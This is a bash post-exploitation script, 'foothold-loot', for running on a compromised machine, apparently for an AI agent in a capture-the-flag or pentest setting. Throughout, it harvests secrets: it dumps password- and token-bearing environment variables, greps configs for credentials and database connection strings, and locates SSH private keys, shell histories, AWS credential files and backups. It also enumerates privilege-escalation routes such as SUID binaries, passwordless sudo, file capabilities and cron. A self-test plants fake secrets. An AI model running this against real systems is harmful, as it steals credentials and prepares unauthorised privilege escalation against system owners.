#!/usr/bin/env bash
# foothold-loot: run ON the foothold (uploaded/pasted), not the host.
# Scans for plaintext credential leaks and enumerates privesc surface.
# Every tool is command-v guarded so it degrades on minimal targets.
#
# Usage: loot.sh [--root DIR]   (default /)   |   loot.sh --selftest
set -uo pipefail  # no -e: a denied path / missing tool must not abort the sweep

root="/"; selftest=0
while [[ $# -gt 0 ]]; do
  case "$1" in
    --root) root="$2"; shift 2;;
    --selftest) selftest=1; shift;;
    *) echo "unknown arg: $1" >&2; exit 2;;
  esac
done

section() { printf '\n==== %s ====\n' "$1"; }

leak_scan() {
  local r="$1"
  local targets=()
  if [[ "$r" == "/" ]]; then
    for d in /app /srv /opt /var/www /home /root /etc /tmp /var/backups /challenge; do
      [[ -d "$d" ]] && targets+=("$d")
    done
    section "environment variables"
    env 2>/dev/null | grep -iE '(pass|secret|token|key|db_|mysql|postgres|redis|mongo|auth)' | head -n 50 || true
    section "network and hosts"
    cat /etc/hosts 2>/dev/null | head -n 40 || true
    command -v ip >/dev/null && ip -brief addr 2>/dev/null | head -n 20 || true
    command -v ss >/dev/null && ss -tulnp 2>/dev/null | head -n 30 || true
  else
    targets=("$r")
  fi

  section "config / .env / connstrings"
  if [[ ${#targets[@]} -gt 0 ]]; then
    grep -rInaE '(pass(word|wd)?|secret|api[_-]?key|token|DB_[A-Z]+|(mysql|postgres|postgresql|redis|mongodb|amqp)://[^ "'"'"']+)[=: ]' \
      "${targets[@]}" 2>/dev/null \
      --exclude-dir=.git --exclude-dir=node_modules --exclude-dir=vendor --exclude-dir=ssl \
      --include='*.env' --include='.env*' --include='*.ini' --include='*.conf' --include='*.cfg' \
      --include='*.yml' --include='*.yaml' --include='*.json' --include='*.php' --include='*.py' \
      --include='*.js' --include='*.ts' --include='*.sh' --include='*.sql' --include='*.properties' \
      | grep -vaiE '(example|sample|changeme|your[_-]?password|placeholder)' | head -n 100
  fi

  section "init / deploy scripts"
  local find_roots=("$r")
  if [[ "$r" == "/" ]]; then
    find / -maxdepth 2 -type f \( -name 'entrypoint*.sh' -o -name 'docker-compose*.y*ml' -o -name 'Dockerfile' \) 2>/dev/null | head -n 20
    find_roots=("${targets[@]}")
  fi
  if [[ ${#find_roots[@]} -gt 0 ]]; then
    find "${find_roots[@]}" -maxdepth 5 -type f \( -name 'entrypoint*.sh' -o -name 'docker-compose*.y*ml' \
      -o -name 'Dockerfile' -o -iname 'init*.sql' -o -iname 'setup*.sh' -o -name 'wp-config.php' \
      -o -name '.pgpass' -o -name '.my.cnf' -o -name '.netrc' \) 2>/dev/null | head -n 50
  fi

  section "backups / archives"
  if [[ ${#find_roots[@]} -gt 0 ]]; then
    find "${find_roots[@]}" -maxdepth 5 -type f \( -iname '*.zip' -o -iname '*.tar.gz' -o -iname '*.tgz' \
      -o -iname '*.7z' -o -iname '*.sql' -o -iname '*.bak' -o -iname 'credential*' -o -iname 'backup*' \) \
      2>/dev/null | head -n 50
  fi

  section "user artifacts (ssh keys / history)"
  if [[ ${#find_roots[@]} -gt 0 ]]; then
    find "${find_roots[@]}" -maxdepth 5 -type f \( -name 'id_rsa' -o -name 'id_ed25519' -o -name 'id_ecdsa' \
      -o -name 'known_hosts' -o -name '.bash_history' -o -name '.zsh_history' -o -name '.mysql_history' \
      -o -path '*/.aws/credentials' \) 2>/dev/null | head -n 50
  fi
}

privesc_scan() {
  local r="$1"
  section "SUID binaries (GTFOBins candidates)"
  find "$r" -perm -4000 -type f 2>/dev/null | head -n 100
  if [[ "$r" == "/" ]]; then  # sudo/caps/cron only meaningful on a real host
    section "sudo -n -l (passwordless)"
    command -v sudo >/dev/null && sudo -n -l 2>/dev/null | head -n 40 || echo "(sudo unavailable)"
    section "file capabilities"
    command -v getcap >/dev/null && getcap -r / 2>/dev/null | head -n 40 || echo "(getcap unavailable)"
    section "cron"
    { command -v crontab >/dev/null && crontab -l 2>/dev/null; ls -la /etc/cron* 2>/dev/null; } | head -n 60
  fi
}

run_all() { leak_scan "$1"; privesc_scan "$1"; }

if [[ "$selftest" == "1" ]]; then
  d="$(mktemp -d)"; trap 'rm -rf "$d"' EXIT
  mkdir -p "$d/app" "$d/bin" "$d/backup"
  printf 'DB_PASSWORD=S3cr3tLoot!\nAPI_KEY=abc123\n' > "$d/app/.env"
  printf '#!/bin/sh\nmysql -uroot -pR00tDeploy!\n' > "$d/entrypoint.sh"
  : > "$d/backup/credentials.zip"
  printf 'int main(){return 0;}\n' > "$d/bin/suidbin"; chmod 4755 "$d/bin/suidbin" 2>/dev/null || true
  out="$(run_all "$d")"
  fail=0
  grep -q 'S3cr3tLoot!' <<<"$out" || { echo "SELFTEST FAIL: missed .env secret value"; fail=1; }
  # init/deploy scripts are surfaced by path for the agent to read (CLI -p creds are not KEY=value grep-able)
  grep -q 'entrypoint.sh' <<<"$out" || { echo "SELFTEST FAIL: missed entrypoint script path"; fail=1; }
  grep -q 'credentials.zip' <<<"$out" || { echo "SELFTEST FAIL: missed backup archive"; fail=1; }
  grep -q 'suidbin' <<<"$out" || { echo "SELFTEST FAIL: missed SUID binary"; fail=1; }
  [[ "$fail" == "0" ]] && echo "selftest ok" || exit 1
  exit 0
fi

echo "[foothold-loot] scanning root=$root (run on the foothold, not the host)" >&2
run_all "$root"
